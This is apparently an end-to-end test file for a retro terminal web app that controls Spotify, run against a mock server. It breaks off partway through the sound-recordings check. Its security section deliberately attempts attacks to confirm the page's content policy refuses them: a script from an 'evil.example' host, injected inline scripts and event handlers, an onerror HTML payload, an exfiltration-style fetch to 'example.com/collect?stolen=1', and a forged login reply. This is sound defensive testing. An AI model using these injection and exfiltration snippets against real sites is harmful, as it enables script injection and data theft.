// End-to-end check: the real app in headless Chrome, driven only by key presses, talking to the
// stand-in Spotify in mock-spotify.mjs. Run with `npm run e2e`. Screenshots land in tools/shots/.
import fs from 'node:fs';
import path from 'node:path';
import { launch, sleep, root, here } from './chrome.mjs';
import { serveProject } from './serve.mjs';
import { createMock, CATALOGUE } from './mock-spotify.mjs';
import { buildDemoPage } from './build-demo-page.mjs';

const shots = path.join(here, 'shots');
const REAL_HOSTS = "connect-src 'self' https://api.spotify.com https://accounts.spotify.com";
const SCOPES = 'user-read-playback-state user-read-currently-playing user-modify-playback-state';
let config = {};
let mockPort = 0;

/* A stand-in for Spotify's in-page player, for the checks. It answers the calls the terminal makes and
   keeps count of them. How connecting goes is set by the check: 'ready', 'never', or an error's name. */
const FAKE_PLAYER = `(() => {
  const log = window.__fakePlayer = { made: 0, connects: 0, disconnects: 0, activated: 0, resumed: 0, tokens: [], name: '', mode: localStorage.getItem('fakePlayerMode') || 'ready' };
  class Player {
    constructor(opts) { this.opts = opts; this.listeners = {}; log.made++; log.name = opts.name; window.__fakePlayerObject = this; }
    addListener(name, fn) { (this.listeners[name] = this.listeners[name] || []).push(fn); return true; }
    emit(name, arg) { for (const fn of this.listeners[name] || []) fn(arg); }
    connect() {
      log.connects++;
      return new Promise((done) => this.opts.getOAuthToken((token) => {
        log.tokens.push(token);
        if (log.mode === 'ready') { setTimeout(() => this.emit('ready', { device_id: 'thisscreen' }), 60); done(true); }
        else if (log.mode === 'never') done(true);
        else { this.emit(log.mode, { message: 'the stand-in says ' + log.mode }); done(false); }
      }));
    }
    disconnect() { log.disconnects++; }
    activateElement() { log.activated++; return Promise.resolve(); }
    resume() { log.resumed++; return Promise.resolve(); }
  }
  window.Spotify = { Player };
  if (typeof window.onSpotifyWebPlaybackSDKReady === 'function') window.onSpotifyWebPlaybackSDKReady();
})();`;

/* Serves the project as it is, with three test-only changes: config.js comes from the scenario,
   app.js gets two lines added that let the test read the terminal's state, and the one line of the
   page's content policy that names Spotify's servers names the stand-in instead. The rest of the
   policy is the real one, so everything here runs under it. */
const app = serveProject({
  extra: {
    '/config.js': () => ({ type: 'text/javascript; charset=utf-8', body: 'window.MUSIC6000 = ' + JSON.stringify(config) + ';' }),
    '/fake-player.js': () => ({ type: 'text/javascript; charset=utf-8', body: FAKE_PLAYER }),
    '/framed.html': () => ({ type: 'text/html; charset=utf-8', body: '<!doctype html><meta charset="utf-8"><link rel="icon" href="data:,"><title>a page framing the terminal</title><iframe src="/" width="900" height="600"></iframe>' }),
  },
  rewrite: (urlPath, text) => {
    if (urlPath === '/js/app.js') return text + "\nimport { interferenceNow } from './tube.js';\nwindow.__dbg = { T, S, P, Sound, Music, Saver, Player, glitch, interferenceNow };\n";
    if (urlPath === '/index.html') {
      if (!text.includes(REAL_HOSTS)) throw new Error('index.html no longer limits connections to Spotify');
      return text.replace(REAL_HOSTS, "connect-src 'self' http://127.0.0.1:" + mockPort);
    }
    return undefined;
  },
});

const results = [];
function check(ok, label, detail = '') {
  results.push({ ok: !!ok, label });
  console.log((ok ? '  ok   ' : '  FAIL ') + label + (ok || !detail ? '' : '\n         ' + String(detail).split('\n').join('\n         ')));
}

const appPort = await app.listen();
const appUrl = `http://127.0.0.1:${appPort}/`;
const mock = createMock({ clientId: 'test-client-id', redirectUris: [appUrl] });
mockPort = await mock.listen();
const page = await launch();

const transcript = () => page.js('__dbg.T.lines.map((l) => l.map((c) => c.c).join("").trimEnd()).join("\\n")');
const statusBar = () => page.js('__dbg.T.status.left + " | " + __dbg.T.status.right');
/* The states the old lamps showed: pwr, link, play, snd. They live on the tube element now. */
const lamp = (id) => page.js(`document.getElementById("tube").dataset["${id}"]`);
async function waitFor(fn, what, timeout = 25000) {
  const t0 = Date.now();
  while (Date.now() - t0 < timeout) {
    try { if (await fn()) return; } catch { /* the page may be between documents */ }
    await sleep(80);
  }
  throw new Error('timed out waiting for ' + what);
}
const ready = () => waitFor(() => page.js('!!(window.__dbg && !__dbg.S.busy && __dbg.T.input)'), 'the prompt');
const dormant = () => waitFor(() => page.js('document.readyState === "complete" && !!window.__dbg && __dbg.S.mode === "standby"'), 'standby');
async function line(text) { await page.type(text); await page.key('Enter'); await ready(); }
async function says(needle, label) { const t = await transcript(); check(t.includes(needle), label || 'says "' + needle + '"', 'screen:\n' + t); }
async function wakeUp() { await dormant(); await page.key('x'); await ready(); }

const scenarios = {
  /* The whole journey with a Spotify link: log in, find a song, choose a speaker, play, and so on. */
  async spotify() {
    config = { clientId: 'test-client-id', authBase: `http://127.0.0.1:${mockPort}`, apiBase: `http://127.0.0.1:${mockPort}/v1`, sleepAfterMinutes: 0 };
    await page.view(1180, 820, 2, 'light');
    await page.goto(appUrl);
    await dormant();
    check(await page.js('document.getElementById("deck").hidden'), 'no on-screen keyboard by default');
    await page.shot(path.join(shots, 'spotify-0-standby.png'));
    await page.key('Tab');
    check(await page.js('__dbg.S.mode') !== 'standby', 'any key wakes it, Tab included');
    await ready();
    await says('ARCHIVE ....... NOT LINKED');
    await says('TYPE LINK TO CONNECT SPOTIFY.');
    check((await statusBar()).includes('NOT LINKED'), 'status bar shows it is not linked');
    check(await lamp('link') === 'warn', 'LINK lamp is amber before login');
    await line('play yellow');
    await says('ARCHIVE NOT LINKED.', 'PLAY is refused politely before login');

    await page.type('link');
    await page.key('Enter');
    await waitFor(() => page.js('location.search === "" && document.readyState === "complete" && !!window.__dbg && __dbg.S.mode === "standby" && __dbg.Music.linked()'), 'the return from the login');
    const auth = mock.sent('GET', '/authorize')[0];
    check(auth && auth.query.client_id === 'test-client-id' && auth.query.code_challenge_method === 'S256' && auth.query.redirect_uri === appUrl, 'login request carries the client id, PKCE and the exact redirect address');
    check(auth && auth.query.scope === SCOPES, 'login asks for playback control and nothing about the account', auth && auth.query.scope);
    const swap = mock.sent('POST', '/api/token')[0];
    check(swap && swap.body.grant_type === 'authorization_code' && swap.body.code_verifier === '(sent)' && !('client_secret' in swap.body), 'code is swapped for tokens with a verifier and no secret');
    check(await page.js('location.href') === appUrl, 'the code is cleaned out of the address bar');

    await page.key('x');
    await ready();
    await says('ARCHIVE ....... LINKED');
    await says('SPOTIFY LINK COMPLETE.');
    check(await lamp('link') === 'go', 'LINK lamp is green after login');

    await line('play yellow');
    let t = await transcript();
    check(/ 1 +YELLOW +COLDPLAY/.test(t) && / 2 +YELLOW SUBMARINE +THE BEATLES/.test(t), 'results are listed with numbers', t);
    check(!/LATE NIGHT/.test(t), 'the explicit song is left out', t);
    check(await page.js('__dbg.S.pick.items.length') === 2, 'the repeat of the same song is left out');
    const search = mock.sent('GET', '/v1/search')[0];
    check(search && search.query.type === 'track' && search.query.limit === '10', 'search asks for tracks, ten at most');
    await page.shot(path.join(shots, 'spotify-1-results.png'));
    await line('1');
    await says('MORE THAN ONE SPEAKER FOUND.', 'with two idle speakers it asks which, and plays nothing');
    check(mock.sent('PUT', '/v1/me/player/play').length === 0, 'nothing was sent to play yet');

    await line('speaker');
    await says('KITCHEN ECHO');
    await page.key('ArrowDown');
    await page.key('ArrowDown');
    check(await page.js('__dbg.S.pick.sel') === 1, 'arrow keys move through the list');
    await sleep(350);
    await page.shot(path.join(shots, 'spotify-2-speaker-highlight.png'));
    await page.key('Enter');
    await ready();
    await says('MUSIC WILL PLAY ON PLAYROOM', 'ENTER on a highlighted row chooses it');
    const move = mock.sent('PUT', '/v1/me/player')[0];
    check(move && JSON.stringify(move.body) === '{"device_ids":["playroom"],"play":false}', 'the speaker choice is sent as a transfer');

    await line('play yellow');
    await line('1');
    await says('PLAYBACK STARTED.');
    const play = mock.sent('PUT', '/v1/me/player/play')[0];
    check(play && play.query.device_id === 'playroom' && JSON.stringify(play.body) === '{"uris":["spotify:track:yellow1"]}', 'the song is sent to the chosen speaker', JSON.stringify(play));
    await sleep(1300);
    check((await statusBar()).includes('YELLOW - COLDPLAY'), 'status bar shows the song', await statusBar());
    check(await lamp('play') === 'go', 'PLAY lamp is lit');
    await page.shot(path.join(shots, 'spotify-3-playing.png'));

    await line('volume 7');
    const vol = mock.sent('PUT', '/v1/me/player/volume')[0];
    check(vol && vol.query.volume_percent === '78', 'VOLUME 7 is sent as 78 per cent');
    await line('queue yellow submarine');
    await says('LINED UP: YELLOW SUBMARINE');
    const q = mock.sent('POST', '/v1/me/player/queue')[0];
    check(q && q.query.uri === 'spotify:track:sub', 'QUEUE sends the song to the queue');
    await line('skip');
    await says('NOW PLAYING: YELLOW SUBMARINE', 'SKIP moves on and names the new song');
    await line('pause');
    await says('MUSIC ON HOLD.', 'PAUSE works even when the answer is not JSON');
    check(await lamp('play') === 'off', 'PLAY lamp goes out on pause');
    await line('resume');
    await says('PLAYBACK RESUMED.');

    mock.expireTokens();
    await line('clear');
    await line('status');
    await says('NOW PLAYING: YELLOW SUBMARINE', 'an expired token is renewed without anyone noticing');
    await says('ON PLAYROOM');
    check(mock.sent('POST', '/api/token').some((r) => r.body.grant_type === 'refresh_token' && r.body.client_id === 'test-client-id'), 'a refresh was sent with the client id');

    await line('play grown');
    await says('THAT ONE IS FOR GROWN-UPS ONLY.');
    await page.key('ArrowUp');
    check(await page.js('__dbg.T.input.text') === 'PLAY GROWN', 'up arrow brings back the last command');
    await page.key('Escape');
    check(await page.js('__dbg.T.input.text') === '', 'Escape clears the line');
    await line('plya');
    await says('DID YOU MEAN PLAY?');

    await page.goto(appUrl);
    await wakeUp();
    await says('ARCHIVE ....... LINKED', 'the link survives a reload');
    t = await transcript();
    check(!t.includes('SPOTIFY LINK COMPLETE.'), 'and is not announced a second time');
    check((await statusBar()).includes('YELLOW SUBMARINE'), 'what is playing is picked up on waking', await statusBar());
    await line('unlink');
    await says('TYPE YES TO REMOVE IT.');
    await line('yes');
    await says('LINK REMOVED.');
    check(await lamp('link') === 'warn', 'LINK lamp is amber again');
    await line('status');
    await says('ARCHIVE NOT LINKED.');
    const strangers = [...new Set(page.requests)].filter((u) => !u.startsWith(appUrl) && !u.startsWith(`http://127.0.0.1:${mockPort}/`));
    check(strangers.length === 0, 'through all of that the page contacted nobody but itself and Spotify', strangers.join('\n'));
  },

  /* Albums: an artist's records a page at a time, the songs on one, and playing from a song. */
  async albums() {
    config = { clientId: 'test-client-id', authBase: `http://127.0.0.1:${mockPort}`, apiBase: `http://127.0.0.1:${mockPort}/v1`, sleepAfterMinutes: 0 };
    /* A short, wide screen, so that fourteen songs do not fit on it and the lists have to turn pages. */
    await page.view(1180, 600, 2, 'dark');
    await page.goto(appUrl);
    await dormant();
    if (!(await page.js('__dbg.Music.linked()'))) {
      await page.key('x');
      await ready();
      await page.type('link');
      await page.key('Enter');
      await waitFor(() => page.js('location.search === "" && document.readyState === "complete" && !!window.__dbg && __dbg.S.mode === "standby" && __dbg.Music.linked()'), 'the return from the login');
    }
    await page.key('x');
    await ready();
    await line('speaker');
    await line('1');
    await says('MUSIC WILL PLAY ON KITCHEN ECHO');
    /* Only what the stand-in is asked from here on counts. */
    const mark = mock.st.log.length;
    const since = (method, route) => mock.st.log.slice(mark).filter((r) => r.method === method && r.path === route);
    const rows = await page.js('__dbg.T.rows'), per = Math.max(2, rows - 3);
    check(per >= 4 && per < 14, 'the lists are longer than the screen, so they will need pages', rows + ' rows');

    await line('albums');
    await says('WHICH ARTIST?');
    check(await page.js('__dbg.T.input.prompt') === 'ARTIST> ', 'ALBUMS asks which artist');
    await line('beatles');
    await says(`ALBUMS BY THE BEATLES  1-${per} OF 15`, 'the albums are listed under the artist, a page at a time');
    let t = await transcript();
    check(/ 1 +1 +2000/.test(t) && / 2 +PAST MASTERS +1988/.test(t) && / 3 +LET IT BE +1970/.test(t), 'newest first, each with its year', t);
    check((t.match(/ABBEY ROAD/g) || []).length === 1, 'an album in two editions is listed once', t);
    await says('TYPE A NUMBER. MORE SHOWS MORE.');
    const artistSearch = since('GET', '/v1/search')[0];
    check(artistSearch && artistSearch.query.type === 'artist' && Number(artistSearch.query.limit) <= 10, 'it searches for an artist', JSON.stringify(artistSearch && artistSearch.query));
    const asked = since('GET', '/v1/artists/beatles/albums');
    check(asked.length === 2 && asked.every((r) => r.query.limit === '10' && r.query.include_groups === 'album,compilation') && asked[0].query.offset === '0' && asked[1].query.offset === '10',
      'and asks for the albums ten at a time', JSON.stringify(asked.map((r) => r.query)));
    await page.shot(path.join(shots, 'albums-1-list.png'));
    await line('more');
    await says(`ALBUMS BY THE BEATLES  ${per + 1}-15 OF 15`, 'MORE turns the page');
    await says('PLEASE PLEASE ME');
    await says('TYPE A NUMBER. BACK GOES BACK.');
    await line('more');
    await says('THAT IS ALL OF THEM.');
    await line('back');
    check((await transcript()).split(`ALBUMS BY THE BEATLES  1-${per} OF 15`).length === 3, 'BACK turns it back');
    await line('99');
    await says('TYPE A NUMBER FROM 1 TO 15.', 'a number that is not in the list is refused');

    const revolver = CATALOGUE.ALBUMS.find((a) => a.id === 'revolver').tracks;
    await line('9');
    await says(`REVOLVER  1-${per} OF 14`, 'choosing an album lists its songs');
    t = await transcript();
    check(/ 1 +TAXMAN +02:30/.test(t) && / 6 +YELLOW SUBMARINE +02:38/.test(t), 'in order, each with its length', t);
    const songs = since('GET', '/v1/albums/revolver/tracks');
    check(songs.length === 1 && songs[0].query.limit === '50', 'the songs are asked for in one go', JSON.stringify(songs.map((r) => r.query)));
    await line('more');
    await says(`REVOLVER  ${per + 1}-14 OF 14`);
    await page.key('ArrowDown');
    await sleep(350);
    await page.shot(path.join(shots, 'albums-2-songs-highlight.png'));
    await page.key('Enter');
    await ready();
    await says(`NUMBER> ${per + 1}`, 'an arrow choice on a later page is echoed as its number in the whole list');
    await says('LOADING ' + revolver[per].name.toUpperCase(), 'and the album plays from that song');
    await says('PLAYBACK STARTED.');
    const left = revolver.length - per - 1;
    await says(left === 1 ? '1 MORE SONG TO FOLLOW.' : left + ' MORE SONGS TO FOLLOW.');
    const run = since('PUT', '/v1/me/player/play').pop();
    check(run && run.query.device_id === 'kitchen' && JSON.stringify(run.body.uris) === JSON.stringify(revolver.slice(per).map((x) => 'spotify:track:' + x.id)),
      'the rest of the album is sent as one list to the chosen speaker', JSON.stringify(run));
    await sleep(1300);
    check((await statusBar()).includes(revolver[per].name.toUpperCase()), 'the status bar shows the song', await statusBar());

    await line('clear');
    await line('albums somebody');
    t = await transcript();
    check(t.includes('ONE ALBUM BY SOMEBODY') && !t.includes('SOMEBODY ELSE'), 'the artist named exactly is the one used, not the first answer', t);
    check(/ 1 +MORNING AFTER/.test(t) && / 2 +SECOND MORNING/.test(t) && !/YELLOW FEVER/.test(t), 'a song with explicit lyrics is left off the album', t);
    await line('1');
    await says('LOADING LATE NIGHTS');
    await says('1 MORE SONG TO FOLLOW.');
    const clean = since('PUT', '/v1/me/player/play').pop();
    check(clean && JSON.stringify(clean.body.uris) === '["spotify:track:morning","spotify:track:morning2"]', 'and is not sent to play', JSON.stringify(clean && clean.body));
    const before = since('PUT', '/v1/me/player/play').length;
    await line('open albums by somebody else');
    await says('GROWN FOLKS');
    await says('THAT ONE IS FOR GROWN-UPS ONLY.', 'an album of nothing but explicit songs is refused');
    check(since('PUT', '/v1/me/player/play').length === before, 'and nothing is sent to play');
    await line('albums newcomer');
    await says('ONE ALBUM BY NEWCOMER');
    await says('LOADING FIRST SONG', 'an artist with only singles has those listed, and a single plays straight away');
    check(since('GET', '/v1/artists/newcomer/albums').map((r) => r.query.include_groups).join(' / ') === 'album,compilation / single', 'singles are asked for only when there are no albums');
    await line('albums silent');
    await says('NO ALBUMS FOUND FOR SILENT PARTNER.');
    await line('artist zzzz');
    await says('NO ARTIST FOUND FOR ZZZZ.');
    await says('CHECK THE SPELLING AND TRY AGAIN.');
    await line('albms');
    await says('DID YOU MEAN ALBUMS?');
    const strangers = [...new Set(page.requests)].filter((u) => !u.startsWith(appUrl) && !u.startsWith(`http://127.0.0.1:${mockPort}/`));
    check(strangers.length === 0, 'through all of that the page contacted nobody but itself and Spotify', strangers.join('\n'));
    /* Leave the terminal as this found it: unlinked, for whichever check comes next. */
    await line('unlink');
    await line('yes');
    await says('LINK REMOVED.');
  },

  /* This screen as the speaker, with a stand-in for Spotify's in-page player. Whether real music
     comes out cannot be checked here: this is everything around it. */
  async player() {
    const base = { clientId: 'test-client-id', authBase: `http://127.0.0.1:${mockPort}`, apiBase: `http://127.0.0.1:${mockPort}/v1`, sleepAfterMinutes: 0 };
    const kit = appUrl + 'fake-player.js';
    const screen = { id: 'thisscreen', name: 'MU/SIC 6000', type: 'Computer', volume_percent: 100 };
    const listScreen = (on) => { mock.st.devices = mock.st.devices.filter((d) => d.id !== 'thisscreen'); if (on) mock.st.devices.push(screen); else if (mock.st.activeId === 'thisscreen') mock.st.activeId = null; };
    const fetched = () => page.requests.filter((u) => u === kit).length;
    const mark = mock.st.log.length;
    const since = (method, route) => mock.st.log.slice(mark).filter((r) => r.method === method && r.path === route);
    const login = async () => {
      await page.type('link');
      await page.key('Enter');
      await waitFor(() => page.js('location.search === "" && document.readyState === "complete" && !!window.__dbg && __dbg.S.mode === "standby" && __dbg.Music.linked()'), 'the return from the login');
    };

    config = { ...base, playHere: true, sdkUrl: kit };
    listScreen(false);
    await page.view(1180, 820, 2, 'dark');
    await page.goto(appUrl);
    await dormant();
    await page.js('localStorage.removeItem("fakePlayerMode"); localStorage.removeItem("music6000.speaker")');
    if (await page.js('__dbg.Music.linked()')) { await page.key('x'); await ready(); await line('unlink'); await line('yes'); await page.goto(appUrl); await dormant(); }
    await page.key('x');
    await ready();
    check(fetched() === 0 && !(await page.js('"Spotify" in window')), 'until the terminal is linked, Spotify’s player is not fetched');
    check(!(await transcript()).includes('SPEAKER .......'), 'and start-up says nothing about a speaker');
    check(await lamp('here') === 'warn', 'the screen is marked as not yet a speaker');
    await login();
    const asked = since('GET', '/authorize').pop();
    check(asked && asked.query.scope === SCOPES + ' streaming user-read-email user-read-private', 'with the switch on, the login asks for the streaming permission too', asked && asked.query.scope);

    listScreen(true);                                   // Spotify lists a player once it has connected
    await page.key('x');
    await ready();
    await says('SPEAKER ....... THIS SCREEN', 'once linked, start-up reports this screen as the speaker');
    let fake = await page.js('window.__fakePlayer');
    check(fake && fake.made === 1 && fake.name === 'MU/SIC 6000' && fetched() === 1, 'the player is fetched once and made once, under the terminal’s name', JSON.stringify(fake));
    check(fake && fake.tokens.length >= 1 && mock.st.access.has(fake.tokens[0]), 'and is handed an access token that Spotify accepts');
    check(await lamp('here') === 'go', 'the screen is marked as a speaker');
    check(await page.js('__dbg.Sound.session') === 'playback', 'and the device is told this page is the music player');
    await page.shot(path.join(shots, 'player-1-this-screen.png'));

    const pressed = fake.activated;
    await line('play starman');
    await says('PLAYBACK STARTED.');
    let sent = since('PUT', '/v1/me/player/play').pop();
    check(sent && sent.query.device_id === 'thisscreen', 'a song asked for here plays here, with two other speakers idle and nobody asked which', JSON.stringify(sent && sent.query));
    check(await page.js('__fakePlayer.activated') > pressed, 'the key press that asked for it was passed to the player first');
    await sleep(1200);
    await line('status');
    await says('ON MU/SIC 6000');

    await line('speaker');
    let t = await transcript();
    check(/MU\/SIC 6000 +THIS SCREEN/.test(t) && /KITCHEN ECHO/.test(t), 'the speaker list says which one is this screen', t);
    await line('1');
    await says('MUSIC WILL PLAY ON KITCHEN ECHO');
    await line('play starman');
    sent = since('PUT', '/v1/me/player/play').pop();
    check(sent && sent.query.device_id === 'kitchen', 'a speaker that was chosen still wins over this screen', JSON.stringify(sent && sent.query));
    await line('speaker');
    await line('3');
    await says('MUSIC WILL PLAY ON MU/SIC 6000');
    await line('albums newcomer');
    sent = since('PUT', '/v1/me/player/play').pop();
    check(sent && sent.query.device_id === 'thisscreen', 'and this screen can be chosen back, for albums as for songs', JSON.stringify(sent && sent.query));

    await page.js('__fakePlayerObject.emit("autoplay_failed", null)');
    check(await page.js('__dbg.Player.blocked') === true, 'if the browser holds the sound back, the terminal knows');
    await page.key('a');
    fake = await page.js('window.__fakePlayer');
    check(fake.resumed === 1 && await page.js('__dbg.Player.blocked') === false, 'and the next key press starts it', JSON.stringify(fake));
    await page.key('Escape');

    /* Music that stops by itself: Spotify's player says why, and the terminal keeps what it said. */
    const heard = (paused, position) => `__fakePlayerObject.emit('player_state_changed', { paused: ${paused}, position: ${position}, track_window: { current_track: { uri: 'spotify:track:starman', name: 'Starman' } } })`;
    await page.js(heard(false, 1000));
    await page.js(heard(true, 5000));
    await page.js(`__fakePlayerObject.emit('account_error', { message: 'This functionality is restricted to premium users only' })`);
    await sleep(600);
    check(await lamp('here') === 'warn' && await page.js('__dbg.Player.ready') === false, 'when Spotify\u2019s player gives up part-way through, this screen stops counting as a speaker');
    await line('clear');
    await line('status');
    await says('THIS SCREEN: SPOTIFY PREMIUM IS NEEDED FOR THAT.', 'STATUS says so');
    await line('clear');
    await line('player');
    t = await transcript();
    check(t.includes('PLAYER REPORT') && t.includes(' STATE     FAILED') && t.includes(' REASON    SPOTIFY PREMIUM IS NEEDED FOR THAT.'), 'PLAYER reports the state and the reason', t);
    check(/PLAYING AT 00:01 STARMAN/.test(t) && /PAUSED AT 00:05 STARMAN/.test(t) && /ACCOUNT REFUSED: THIS FUNCTIONALITY IS RESTRICTED/.test(t), 'and what Spotify\u2019s player said, in its own words and in the order it said them', t);
    check(/ DEVICE +MAC CHROME/.test(t) && / REFUSED +NOTHING/.test(t) && / HERE +NO/.test(t), 'with the device, and that the page\u2019s policy refused nothing', t);
    await page.shot(path.join(shots, 'player-2-report.png'));
    await page.js('__fakePlayer.mode = "ready"');
    await line('play starman');
    sent = since('PUT', '/v1/me/player/play').pop();
    check(sent && sent.query.device_id === 'thisscreen' && await lamp('here') === 'go', 'the next song asked for makes it a speaker again and plays here', JSON.stringify(sent && sent.query));

    /* A link made before the switch was on may not stream, and has to be made again. */
    await page.js('(() => { const t = JSON.parse(localStorage.getItem("music6000.tokens")); delete t.scope; localStorage.setItem("music6000.tokens", JSON.stringify(t)); })()');
    listScreen(false);
    const before = fetched();
    await page.goto(appUrl);
    await wakeUp();
    await says('SPEAKER ....... NEEDS A NEW LINK', 'a link made before the switch was on is told apart');
    await says('TYPE LINK TO LET THIS SCREEN PLAY MUSIC.');
    check(fetched() === before, 'and Spotify’s player is not fetched for it');
    check(await page.js('__dbg.Sound.session') === 'ambient', 'nor is the device told this page is the music player');
    await line('play starman');
    await says('MORE THAN ONE SPEAKER FOUND.', 'music can still be sent to the other speakers, as before');
    await login();
    listScreen(true);
    await page.key('x');
    await ready();
    await says('SPEAKER ....... THIS SCREEN', 'typing LINK again is enough to make this screen the speaker');

    /* When Spotify's player cannot start, the terminal says why and carries on as a remote control. */
    listScreen(false);
    mock.st.item = null; mock.st.playing = false; mock.st.queue = [];      // nothing playing, so the top line shows the terminal's own state
    for (const [mode, reason] of [['account_error', 'SPOTIFY PREMIUM IS NEEDED FOR THAT.'], ['initialization_error', 'THIS SCREEN CANNOT PLAY MUSIC ITSELF.'], ['authentication_error', 'TYPE UNLINK, THEN LINK, TO CONNECT IT AGAIN.'], ['never', 'STILL CONNECTING. TRY PLAY IN A MOMENT.']]) {
      await page.js(`localStorage.setItem("fakePlayerMode", "${mode}")`);
      await page.goto(appUrl);
      await wakeUp();
      t = await transcript();
      check(t.includes('SPEAKER ....... NOT READY') && t.includes(reason), 'a player that answers ' + mode + ' is explained: ' + reason, t);
      check(await lamp('here') === 'warn', 'and the screen is not marked as a speaker');
      if (mode !== 'never') check((await statusBar()).includes('SPEAKER FAULT'), 'the top line shows the fault', await statusBar());
    }
    await line('play starman');
    await says('MORE THAN ONE SPEAKER FOUND.', 'and the terminal still works as a remote control');
    await page.js('localStorage.removeItem("fakePlayerMode")');

    /* With the switch off, none of this happens, whatever the link may do. */
    config = { ...base };
    const quiet = fetched();
    await page.goto(appUrl);
    await wakeUp();
    check(fetched() === quiet && !(await page.js('"Spotify" in window')) && !(await transcript()).includes('SPEAKER .......') && await page.js('__dbg.Player') === null, 'with the switch off, nothing is fetched and nothing is said about a speaker');
    check(await lamp('here') === 'off' && await page.js('__dbg.Sound.session') === 'ambient', 'and the terminal’s sounds sit beside other music as before');
    const strangers = [...new Set(page.requests)].filter((u) => !u.startsWith(appUrl) && !u.startsWith(`http://127.0.0.1:${mockPort}/`));
    check(strangers.length === 0, 'through all of that the page contacted nobody but itself and the stand-ins', strangers.join('\n'));
    await page.js('localStorage.removeItem("music6000.speaker")');
    await line('unlink');
    await line('yes');
    await says('LINK REMOVED.');
  },

  /* The page's own defences, tried from the inside. */
  async security() {
    config = { clientId: 'test-client-id', authBase: `http://127.0.0.1:${mockPort}`, apiBase: `http://127.0.0.1:${mockPort}/v1`, sleepAfterMinutes: 0 };
    await page.view(1180, 820, 2, 'light');
    await page.goto(appUrl);
    await wakeUp();
    const policy = await page.js('document.querySelector("meta[http-equiv=Content-Security-Policy]").content');
    /* One outside address is named, twice: Spotify's own address for its in-page player, as a script and as a frame. */
    const rest = policy.replace("script-src 'self' https://sdk.scdn.co;", "script-src 'self';").replace('frame-src https://sdk.scdn.co;', '');
    check(/default-src 'none'/.test(policy) && rest !== policy && !/sdk\.scdn\.co/.test(rest) && /script-src 'self'(;|$)/.test(rest) && !/unsafe-inline|unsafe-eval|\*|https?:\/\/(?!127\.0\.0\.1)/.test(rest), 'the page carries a strict content policy, with Spotify\u2019s player the one outside address in it', policy);
    const before = page.errors.length;
    const elsewhere = await page.js(`(() => { try { const s = document.createElement('script'); s.src = 'https://sdk.scdn.co.evil.example/spotify-player.js'; document.head.appendChild(s); return 'added'; } catch (e) { return 'refused'; } })()`);
    check(elsewhere === 'refused', 'a script from any other address cannot even be added to the page', elsewhere);
    const forged = await page.js(`(() => { try { window.trustedTypes.createPolicy('anything-else', { createScriptURL: (u) => u, createHTML: (h) => h, createScript: (c) => c }); return 'made'; } catch (e) { return 'refused'; } })()`);
    check(forged === 'refused', 'and a policy that would vouch for one cannot be made', forged);
    const script = await page.js(`(() => { try { const s = document.createElement('script'); s.textContent = 'window.__injected = 1'; document.head.appendChild(s); } catch (e) { return 'refused'; } return window.__injected ? 'ran' : 'blocked'; })()`);
    check(script !== 'ran', 'a script injected into the page does not run', script);
    const handler = await page.js(`(() => { try { const d = document.createElement('div'); d.setAttribute('onclick', 'window.__clicked = 1'); document.body.appendChild(d); d.click(); d.remove(); } catch (e) { return 'refused'; } return window.__clicked ? 'ran' : 'blocked'; })()`);
    check(handler !== 'ran', 'an injected click handler does not run', handler);
    const markup = await page.js(`(() => { try { const d = document.createElement('div'); d.innerHTML = '<img src="x" onerror="window.__img = 1">'; return 'accepted'; } catch (e) { return 'refused'; } })()`);
    check(markup === 'refused', 'writing raw HTML into the page is refused outright', markup);
    /* The debugger is normally let off this rule, so ask for it to be held to it like page code is. */
    const evaluated = (await page.send('Runtime.evaluate', {
      expression: `(() => { try { return new Function('return 1')() === 1 ? 'ran' : 'odd'; } catch (e) { return 'refused'; } })()`,
      returnByValue: true, allowUnsafeEvalBlockedByCSP: false,
    })).result.value;
    check(evaluated === 'refused', 'building code from text is refused', evaluated);
    /* Asking for an outside address must be stopped by the page's own policy before anything is sent.
       The browser reports such a stop as an event naming the rule; a mere network failure would not. */
    const reach = await page.js(`new Promise((done) => {
      const seen = (ev) => { document.removeEventListener('securitypolicyviolation', seen); done(ev.effectiveDirective + ' ' + ev.blockedURI); };
      document.addEventListener('securitypolicyviolation', seen);
      fetch('https://example.com/collect?stolen=1', { mode: 'no-cors' }).then(() => done('sent'), () => setTimeout(() => done('failed without a policy report'), 300));
    })`, true);
    check(/^connect-src https:\/\/example\.com/.test(reach), 'the page cannot send anything to an address it was not told about', reach);
    check(!page.requests.some((u) => u.includes('example.com')), 'and no such request left the browser');
    await sleep(200);
    const noise = page.errors.splice(before);          // the browser logs each refusal above; that is the point
    check(noise.length > 0, 'and the browser reported those refusals', String(noise.length));

    /* Words in the address bar must not reach the screen. */
    await page.goto(appUrl + '?error=' + encodeURIComponent('PHONE 0800 123 456 NOW') + '&state=x');
    await wakeUp();
    await says('SPOTIFY LINK WAS REFUSED.');
    let t = await transcript();
    check(!/PHONE|0800/.test(t), 'text planted in the address is not echoed on the tube', t);
    check(await page.js('location.search') === '', 'and is cleaned out of the address');

    /* A login reply the terminal never asked for must not link it. */
    const swaps = mock.sent('POST', '/api/token').length;
    await page.goto(appUrl + '?code=FORGED-CODE&state=FORGED-STATE');
    await wakeUp();
    await says('SPOTIFY LINK FAILED.');
    check(await page.js('__dbg.Music.linked()') === false && mock.sent('POST', '/api/token').length === swaps, 'a forged login reply is thrown away without being sent anywhere');

    /* Inside another page's frame it will not act for the account at all. */
    await page.goto(appUrl + 'framed.html', 1500);
    await waitFor(() => page.js('!!document.querySelector("iframe").contentWindow.__dbg'), 'the framed copy');
    check(await page.js('document.querySelector("iframe").contentWindow.__dbg.Music.kind') === 'demo', 'framed inside another page, it runs as a demo unit only');
  },

  /* The recorded sounds: fetched from the page's own folder, made ready at the first key, and used. */
  async recordings() {
    config = { soundPack: 'sounds/pack.json', sleepAfterMinutes: 0 };
    await page.view(1180, 820, 2, 'dark');
    page.requests.length = 0;
    await page.goto(appUrl);
    await dormant();
    check(await page.js('__dbg.Sound.pack.sounds.length') === 0, 'before any key is pressed, no sound has been made ready');
    await page.key('x');
    await ready();
    await page.js('__dbg.Sound.settle()', true);
    const got = await page.js('__dbg.Sound.pack');
    const want = ['ambience', 'deny', 'error', 'error2', 'fault', 'feed', 'hum', 'key', 'ok', 'ok2', 'powerOff', 'powerOn', 'print', 'print2', 'seek'];
    check(got.name === 'Period hardware' && JSON.stringify(got.sounds) === JSON.stringify(want), 'every recording in the pack was fetched and made ready', JSON.stringify(got));
    const fetched = [...new Set(page.requests)].filter((u) => /\/sounds\//.test(u));
